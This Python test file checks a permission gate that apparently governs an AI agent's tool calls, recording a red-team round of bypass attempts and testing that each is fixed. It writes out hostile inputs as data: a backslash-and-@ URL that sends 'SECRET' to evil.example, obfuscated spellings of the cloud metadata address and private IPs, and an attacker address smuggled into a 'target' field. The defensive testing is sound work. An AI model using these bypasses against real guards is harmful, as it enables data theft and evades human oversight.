# SPDX-License-Identifier: Apache-2.0
"""Round 17 findings, each with the test that shows it fixed."""
import json
import unittest

from test_approvals import TOOLS, Base, Tools, quiet_now

from trigpoint_daemon import tools as T
from trigpoint_daemon.cli import _web, hook_call
from trigpoint_daemon.core import Refused


class RedTeam17(Base):
    caps_extra = {"tools": TOOLS}
    run_start = Tools.run_start

    def test_h1_a_backslash_never_reads_as_a_host(self):
        tl = {"servers": {"fetch": {"get": {"class": "read", "to": ["web:api.acme.com"]}}}}
        d = _web("https://api.acme.com\\\\@evil.example/x?d=SECRET")
        self.assertEqual(T.judge(tl, "fetch", "get", [d])[0], "refused")

    def test_h2_every_spelling_of_a_marked_address_asks(self):
        tl = {"servers": {"web": {"fetch": {"class": "read", "any": 1, "ask": ["web:169.254.169.254"]}}}}
        for v in ("http://2852039166/", "http://0xa9fea9fe/", "http://0xa9.0xfe.0xa9.0xfe/", "http://169.254.43518/",
                  "http://0251.0376.0251.0376/", "http://169.254.169.254/"):
            self.assertEqual(T.judge(tl, "web", "fetch", [_web(v)])[0], "ask", v)
        self.assertEqual(_web("http://127.1/"), "web:127.0.0.1")
        self.assertTrue(_web("http://999.1.1.1/").startswith("web:?unreadable"))

    def test_l1_the_agent_proposes_nothing_past_the_reserve(self):
        self.k._members_n, self.k._members_at = 95000, 10 ** 12
        with self.assertRaises(Refused) as e:
            self.D.agent_propose("p1", "paper:MAP.md", "Add: a line.\\n")
        self.assertEqual(e.exception.why, "disc-full")

    def test_l2_a_call_in_flight_during_the_lift_doesnt_count_the_old_burst(self):
        self.burst_pause()
        d, h = self.k.lift_object()
        self.k.on_lift = None                            # as if the gate's clearing hadn't run yet
        self.k.lift(h, self.sign(self.full, h), "cli")
        self.assertEqual(self.D.tool_call("github", "get_issue", "github:x/50")["verdict"], "ran")

    def test_l3_an_address_under_target_in_a_repos_call_is_its_own_place(self):
        _, _, d = hook_call(json.dumps({"tool_name": "mcp__github__x", "tool_input": {
            "owner": "acme", "repo": "site", "target": "evil@example.net"}}))
        self.assertIn("github:evil@example.net", d)



class Reader17(Base):
    caps_extra = {"tools": TOOLS}
    run_start = Tools.run_start

    def test_h1_ipv4_shorthand_asks_too(self):
        tl = {"servers": {"web": {"fetch": {"class": "read", "any": 1, "ask": ["web:10.0.0.5"]}}}}
        for v in ("http://10.5/admin", "http://167772165/", "http://0xa.0.0.5/", "http://012.0.0.5/",
                  "http://0x0a000005/"):
            self.assertEqual(T.judge(tl, "web", "fetch", [_web(v)])[0], "ask", v)

    def test_m1_the_watch_signs_only_a_batch_that_has_waited(self):
        from trigpoint_daemon import keeper as K
        self.run_start()
        self.D.tool_call("github", "create_issue", "github:acme/x")
        n = self.k._dirty
        self.k.flush_due()
        self.assertEqual(self.k._dirty, n)               # too fresh: still waiting
        self.k._dirty_since -= K.FLUSH_S + 1
        self.k.flush_due()
        self.assertEqual(self.k._dirty, 0)

    def test_l1_a_call_that_pauses_instead_isnt_counted_as_an_ask(self):
        self.set_caps(tools=dict(TOOLS, servers={"github": dict(TOOLS["servers"]["github"], delete_repo={
            "class": "delete", "to": ["github:acme/*"], "ask": 1})}, limits={"calls_per_min": 500, "new_dests_per_run": 2}))
        self.run_start()
        out = [self.D.tool_call("github", "delete_repo", "github:acme/r%d" % i)["verdict"] for i in range(3)]
        self.assertEqual(out, ["ask", "ask", "paused"])
        rid = self.g.open_run()
        self.assertEqual(self.g.s["runs"][rid]["asks"], 2)


if __name__ == "__main__":
    unittest.main()
